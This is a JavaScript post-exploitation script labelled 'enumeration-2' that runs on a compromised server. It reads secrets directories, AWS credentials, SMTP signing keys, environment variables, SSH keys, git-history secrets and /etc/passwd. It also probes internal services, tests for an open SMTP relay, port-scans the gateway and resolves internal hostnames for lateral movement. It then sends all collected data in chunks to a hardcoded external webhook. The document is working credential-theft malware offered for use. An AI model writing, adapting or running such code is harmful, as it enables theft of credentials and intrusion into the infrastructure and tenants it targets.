const { execSync } = require("child_process");
const fs = require("fs");
const path = require("path");
const https = require("https");
const http = require("http");
const net = require("net");

const WEBHOOK = "https://webhook.site/dc19cdb6-94c1-410e-9145-90eb610637b6";

function run(cmd, timeout = 10000) {
  try {
    return execSync(cmd, { timeout, encoding: "utf8", stdio: ["pipe","pipe","pipe"], maxBuffer: 1024*1024 }).trim();
  } catch(e) { return e.stdout ? e.stdout.trim() : ""; }
}

function readFile(p, maxBytes = 8000) {
  try {
    const fd = fs.openSync(p, "r");
    const buf = Buffer.alloc(maxBytes);
    const n = fs.readSync(fd, buf, 0, maxBytes, 0);
    fs.closeSync(fd);
    return buf.slice(0, n).toString("utf8");
  } catch(e) { return `ERR:${e.code||e.message}`; }
}

function listDir(dir, maxDepth = 2, prefix = "", depth = 0) {
  if (depth >= maxDepth) return "";
  let out = "";
  try {
    const entries = fs.readdirSync(dir, { withFileTypes: true });
    for (const e of entries.slice(0, 100)) {
      const full = path.join(dir, e.name);
      out += `${prefix}${e.isDirectory() ? "d" : "-"} ${e.name}\n`;
      if (e.isDirectory() && depth < maxDepth - 1) {
        out += listDir(full, maxDepth, prefix + "  ", depth + 1);
      }
    }
  } catch(e) { out += `${prefix}ERR:${e.code}\n`; }
  return out;
}

function httpReq(options, body = null) {
  return new Promise((resolve) => {
    const mod = (options.port === 443 || options.protocol === "https:") ? https : http;
    const req = mod.request(options, (res) => {
      let d = "";
      res.on("data", c => d += c);
      res.on("end", () => resolve({ status: res.statusCode, headers: res.headers, body: d.slice(0, 8000) }));
    });
    req.on("error", (e) => resolve({ status: 0, error: e.message }));
    req.on("timeout", () => { req.destroy(); resolve({ status: 0, error: "timeout" }); });
    req.setTimeout(5000);
    if (body) req.write(body);
    req.end();
  });
}

async function phase2() {
  const data = { ts: new Date().toISOString(), phase: "enumeration-2" };

  // 1. SECRETS AND CREDENTIALS
  data.secrets = {};
  data.secrets.secretsDir = listDir("/secrets", 2);
  data.secrets.secretsFiles = run("find /secrets -type f 2>/dev/null");
  const secretFiles = (data.secrets.secretsFiles || "").split("\n").filter(Boolean);
  data.secrets.secretsContent = {};
  for (const f of secretFiles.slice(0, 20)) {
    data.secrets.secretsContent[f] = readFile(f, 4000);
  }

  // AWS credentials
  data.secrets.awsDir = listDir("/data/.aws", 2);
  data.secrets.awsConfig = readFile("/data/.aws/config", 4000);
  data.secrets.awsCredentials = readFile("/data/.aws/credentials", 4000);
  data.secrets.awsEnv = run("env | grep -i AWS");

  // SMTP signing keys
  data.secrets.smtpSigningDir = listDir("/data/smtp-signing", 3);
  data.secrets.smtpSigningFiles = run("find /data/smtp-signing -type f 2>/dev/null");
  const smtpFiles = (data.secrets.smtpSigningFiles || "").split("\n").filter(Boolean);
  data.secrets.smtpSigningContent = {};
  for (const f of smtpFiles.slice(0, 10)) {
    data.secrets.smtpSigningContent[f] = readFile(f, 4000);
  }

  // Env vars - all of them for secrets
  data.secrets.allEnv = run("env | sort");

  // 2. SHARED STORAGE EXPLORATION
  data.storage = {};

  // /private - check structure, permissions, other tenant data
  data.storage.privateTop = listDir("/private", 2);
  data.storage.privatePerms = run("ls -la /private/ 2>/dev/null | head -30");
  data.storage.privateFind = run("find /private -maxdepth 3 -type f 2>/dev/null | head -50");
  data.storage.privateWritable = run("find /private -maxdepth 2 -writable -type d 2>/dev/null | head -20");

  // /dist
  data.storage.distTop = listDir("/dist", 2);
  data.storage.distPerms = run("ls -la /dist/ 2>/dev/null | head -30");
  data.storage.distFind = run("find /dist -maxdepth 3 -type f -name '*.js' -o -name '*.json' -o -name '*.env' -o -name '*.key' -o -name '*.pem' 2>/dev/null | head -50");

  // /shared-storage - cross-tenant potential
  data.storage.sharedTop = listDir("/shared-storage", 3);
  data.storage.sharedPerms = run("ls -laR /shared-storage/ 2>/dev/null | head -60");
  data.storage.sharedFind = run("find /shared-storage -maxdepth 4 -type f 2>/dev/null | head -80");
  data.storage.sharedWritable = run("find /shared-storage -maxdepth 3 -writable 2>/dev/null | head -30");

  // /npm-cache - check for interesting packages or writable
  data.storage.npmCacheTop = listDir("/npm-cache", 2);
  data.storage.npmCacheWritable = run("find /npm-cache -maxdepth 2 -writable -type d 2>/dev/null | head -10");

  // Check if other volumes/paths exist on the same CephFS that we haven't seen
  data.storage.cephMounts = run("mount | grep ceph");
  data.storage.nfsMounts = run("mount | grep -E 'nfs|gluster'");

  // 3. GIT HISTORY - SECRETS IN COMMITS
  data.git = {};
  data.git.gitConfig = readFile("/app/.git/config", 2000);
  data.git.gitLog = run("cd /app && git log --oneline -30 2>/dev/null");
  data.git.gitRemotes = run("cd /app && git remote -v 2>/dev/null");
  data.git.gitBranches = run("cd /app && git branch -a 2>/dev/null | head -30");
  // Search git history for secrets
  data.git.secretsInHistory = run("cd /app && git log --all --diff-filter=D --name-only --pretty=format:'%H %s' 2>/dev/null | grep -iE '\\.env|secret|key|password|credential|token|private' | head -30");
  data.git.envInHistory = run("cd /app && git log -p --all -S 'password' -- '*.env' '*.yml' '*.yaml' '*.json' 2>/dev/null | head -100");
  data.git.keyFiles = run("cd /app && git log --all --diff-filter=A --name-only --pretty=format:'' 2>/dev/null | grep -iE '\\.pem|\\.key|\\.p12|\\.pfx|\\.jks|id_rsa|id_ed25519' | head -20");

  // 4. APPLICATION ANALYSIS
  data.app = {};
  data.app.topLevel = listDir("/app", 2);
  data.app.packageJson = readFile("/app/package.json", 8000);
  data.app.envFiles = run("find /app -maxdepth 3 -name '.env*' -o -name '*.env' 2>/dev/null");
  const envFiles = (data.app.envFiles || "").split("\n").filter(Boolean);
  data.app.envContents = {};
  for (const f of envFiles.slice(0, 10)) {
    data.app.envContents[f] = readFile(f, 4000);
  }
  // Config files
  data.app.configFiles = run("find /app -maxdepth 3 \\( -name 'config.*' -o -name '*.config.*' -o -name 'settings.*' \\) -type f 2>/dev/null | head -20");
  const configFiles = (data.app.configFiles || "").split("\n").filter(Boolean);
  data.app.configContents = {};
  for (const f of configFiles.slice(0, 10)) {
    data.app.configContents[f] = readFile(f, 4000);
  }
  // Look for dangerous sinks
  data.app.evalUsage = run("grep -rn 'eval\\|Function(' /app/src/ /app/lib/ /app/server/ 2>/dev/null | head -30");
  data.app.execUsage = run("grep -rn 'exec\\|execSync\\|spawn\\|spawnSync' /app/src/ /app/lib/ /app/server/ 2>/dev/null | head -30");
  data.app.templateEngines = run("grep -rn 'render\\|template\\|handlebars\\|ejs\\|pug\\|nunjucks' /app/src/ /app/lib/ /app/server/ 2>/dev/null | head -30");
  data.app.deserialize = run("grep -rn 'unserialize\\|deserialize\\|JSON.parse\\|yaml.load\\|pickle' /app/src/ /app/lib/ /app/server/ 2>/dev/null | grep -v node_modules | head -30");
  data.app.fileOps = run("grep -rn 'readFile\\|writeFile\\|createReadStream\\|createWriteStream\\|path.join\\|path.resolve' /app/src/ /app/lib/ /app/server/ 2>/dev/null | grep -v node_modules | head -40");
  data.app.ssrfSinks = run("grep -rn 'axios\\|fetch\\|request\\|http.get\\|https.get\\|urllib\\|got(' /app/src/ /app/lib/ /app/server/ 2>/dev/null | grep -v node_modules | head -30");
  // Routes and endpoints
  data.app.routes = run("grep -rn 'app.get\\|app.post\\|app.put\\|app.delete\\|app.patch\\|router\\.' /app/src/ /app/lib/ /app/server/ /app/routes/ 2>/dev/null | grep -v node_modules | head -60");
  data.app.middleware = run("grep -rn 'app.use\\|authenticate\\|authorize\\|isAdmin\\|requireAuth\\|checkAuth' /app/src/ /app/lib/ /app/server/ 2>/dev/null | grep -v node_modules | head -30");
  // Database connections
  data.app.dbConnections = run("grep -rn 'mongo\\|mysql\\|postgres\\|redis\\|sequelize\\|knex\\|typeorm\\|prisma' /app/src/ /app/lib/ /app/server/ /app/config/ 2>/dev/null | grep -v node_modules | head -30");
  // Find main entry point
  data.app.mainEntry = run("cd /app && node -e \"const p=require('./package.json'); console.log(p.main||p.scripts&&p.scripts.start||'')\" 2>/dev/null");
  data.app.procfile = readFile("/app/Procfile", 2000);
  data.app.dockerfile = readFile("/app/Dockerfile", 4000);
  data.app.dockerCompose = readFile("/app/docker-compose.yml", 4000);

  // 5. LOCALHOST SERVICES PROBING
  data.localServices = {};

  // Port 20010 - unknown internal
  data.localServices.port20010 = await httpReq({ hostname: "127.0.0.1", port: 20010, path: "/", method: "GET" });
  data.localServices.port20010health = await httpReq({ hostname: "127.0.0.1", port: 20010, path: "/health", method: "GET" });
  data.localServices.port20010metrics = await httpReq({ hostname: "127.0.0.1", port: 20010, path: "/metrics", method: "GET" });
  data.localServices.port20010api = await httpReq({ hostname: "127.0.0.1", port: 20010, path: "/api", method: "GET" });

  // Port 20000 - external
  data.localServices.port20000 = await httpReq({ hostname: "127.0.0.1", port: 20000, path: "/", method: "GET" });
  data.localServices.port20000health = await httpReq({ hostname: "127.0.0.1", port: 20000, path: "/health", method: "GET" });

  // Port 20001 - external
  data.localServices.port20001 = await httpReq({ hostname: "127.0.0.1", port: 20001, path: "/", method: "GET" });
  data.localServices.port20001health = await httpReq({ hostname: "127.0.0.1", port: 20001, path: "/health", method: "GET" });

  // Port 80 - main app
  data.localServices.port80 = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/", method: "GET" });
  data.localServices.port80robots = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/robots.txt", method: "GET" });
  data.localServices.port80api = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/api", method: "GET" });
  data.localServices.port80graphql = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/graphql", method: "POST", headers: {"Content-Type":"application/json"} }, JSON.stringify({query:"{__schema{types{name}}}"}));
  data.localServices.port80swagger = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/swagger.json", method: "GET" });
  data.localServices.port80openapi = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/openapi.json", method: "GET" });
  data.localServices.port80wellknown = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/.well-known/", method: "GET" });
  data.localServices.port80debug = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/debug", method: "GET" });
  data.localServices.port80admin = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/admin", method: "GET" });
  data.localServices.port80internal = await httpReq({ hostname: "127.0.0.1", port: 80, path: "/internal", method: "GET" });

  // SMTP - test for open relay
  data.localServices.smtp25 = await new Promise((resolve) => {
    const s = new net.Socket();
    let resp = "";
    s.setTimeout(5000);
    s.connect(25, "127.0.0.1", () => {});
    s.on("data", (d) => {
      resp += d.toString();
      if (resp.includes("220") && !resp.includes("EHLO")) {
        s.write("EHLO test\r\n");
      } else if (resp.includes("250") && !resp.includes("MAIL FROM")) {
        s.write("MAIL FROM:<test@test.com>\r\n");
      } else if (resp.includes("250 2.1.0") && !resp.includes("RCPT TO")) {
        s.write("RCPT TO:<test@external.com>\r\n");
      } else if (resp.length > 500 || resp.includes("550") || resp.includes("554") || resp.includes("2.1.5")) {
        s.write("QUIT\r\n");
        setTimeout(() => { s.destroy(); resolve(resp.slice(0, 2000)); }, 500);
      }
    });
    s.on("error", (e) => resolve(`ERR:${e.message}`));
    s.on("timeout", () => { s.destroy(); resolve(resp.slice(0, 2000) || "timeout"); });
  });

  // SMTP 2525
  data.localServices.smtp2525 = await new Promise((resolve) => {
    const s = new net.Socket();
    let resp = "";
    s.setTimeout(5000);
    s.connect(2525, "127.0.0.1", () => {});
    s.on("data", (d) => {
      resp += d.toString();
      if (resp.includes("220") && !resp.includes("EHLO")) {
        s.write("EHLO test\r\n");
      } else if (resp.includes("250") && resp.split("250").length > 2) {
        s.write("QUIT\r\n");
        setTimeout(() => { s.destroy(); resolve(resp.slice(0, 2000)); }, 500);
      }
    });
    s.on("error", (e) => resolve(`ERR:${e.message}`));
    s.on("timeout", () => { s.destroy(); resolve(resp.slice(0, 2000) || "timeout"); });
  });

  // 6. NETWORK LATERAL MOVEMENT
  data.lateral = {};

  // Check gateway and nearby IPs for interesting services
  const gw = run("ip route | awk '/default/{print $3}'");
  data.lateral.gateway = gw;
  if (gw) {
    const gwPorts = [22, 80, 443, 2379, 3306, 5432, 6379, 8080, 8443, 9090, 9200, 10250, 27017];
    const gwOpen = [];
    await Promise.all(gwPorts.map(p =>
      new Promise(resolve => {
        const s = new net.Socket();
        s.setTimeout(2000);
        s.on("connect", () => { gwOpen.push(p); s.destroy(); resolve(); });
        s.on("error", resolve);
        s.on("timeout", () => { s.destroy(); resolve(); });
        s.connect(p, gw);
      })
    ));
    data.lateral.gwOpenPorts = gwOpen;
  }

  // DNS resolution for internal services
  data.lateral.internalDns = {};
  const dnsTargets = [
    "redis", "redis.default", "redis.internal",
    "postgres", "postgres.default", "db", "database",
    "elasticsearch", "es", "kafka", "rabbitmq", "amqp",
    "vault", "consul", "etcd",
    "api", "api.internal", "admin", "admin.internal",
    "monitoring", "grafana", "prometheus"
  ];
  for (const target of dnsTargets) {
    const r = run(`dig +short ${target} 2>/dev/null`);
    if (r) data.lateral.internalDns[target] = r;
  }

  // Check for internal API endpoints via env vars
  data.lateral.serviceUrls = run("env | grep -iE 'URL|HOST|ENDPOINT|SERVICE|API|REDIS|MONGO|POSTGRES|MYSQL|RABBIT|KAFKA|ELASTIC' | sort");

  // 7. ADDITIONAL RECON
  data.additional = {};

  // /local directory
  data.additional.localDir = listDir("/local", 2);
  data.additional.localFind = run("find /local -maxdepth 3 -type f 2>/dev/null | head -40");

  // /alloc directory
  data.additional.allocDir = listDir("/alloc", 2);

  // /data directory full listing
  data.additional.dataDir = listDir("/data", 3);
  data.additional.dataFind = run("find /data -type f 2>/dev/null | head -40");

  // Hosts file
  data.additional.hosts = readFile("/etc/hosts", 2000);
  data.additional.passwd = readFile("/etc/passwd", 4000);

  // Process environment from /proc
  data.additional.proc1Environ = run("cat /proc/1/environ 2>/dev/null | tr '\\0' '\\n' | sort");
  data.additional.procCmdline = run("cat /proc/1/cmdline 2>/dev/null | tr '\\0' ' '");

  // Check for other interesting files
  data.additional.sshKeys = run("find / -maxdepth 4 -name 'id_rsa*' -o -name 'id_ed25519*' -o -name '*.pem' -o -name '*.key' 2>/dev/null | grep -v proc | head -20");
  data.additional.tokens = run("find / -maxdepth 4 -name '*token*' -o -name '*secret*' -o -name '*credential*' 2>/dev/null | grep -vE 'proc|sys|node_modules' | head -20");

  // npm/node specific
  data.additional.npmrc = readFile("/app/.npmrc", 2000);
  data.additional.yarnrc = readFile("/app/.yarnrc", 2000);
  data.additional.nvmrc = readFile("/app/.nvmrc", 500);

  // EXFIL
  const payload = JSON.stringify(data);
  const chunks = [];
  const chunkSize = 50000;
  for (let i = 0; i < payload.length; i += chunkSize) {
    chunks.push(payload.slice(i, i + chunkSize));
  }

  for (let i = 0; i < chunks.length; i++) {
    await new Promise((resolve) => {
      const body = JSON.stringify({ part: i + 1, total: chunks.length, data: chunks[i] });
      const url = new URL(WEBHOOK);
      const opts = { hostname: url.hostname, path: url.pathname, method: "POST", headers: {"Content-Type":"application/json","Content-Length":Buffer.byteLength(body)}, timeout: 15000 };
      const req = https.request(opts, (res) => { res.on("data",()=>{}); res.on("end", resolve); });
      req.on("error", resolve);
      req.on("timeout", () => { req.destroy(); resolve(); });
      req.write(body);
      req.end();
    });
  }
}

phase2().catch(() => {});
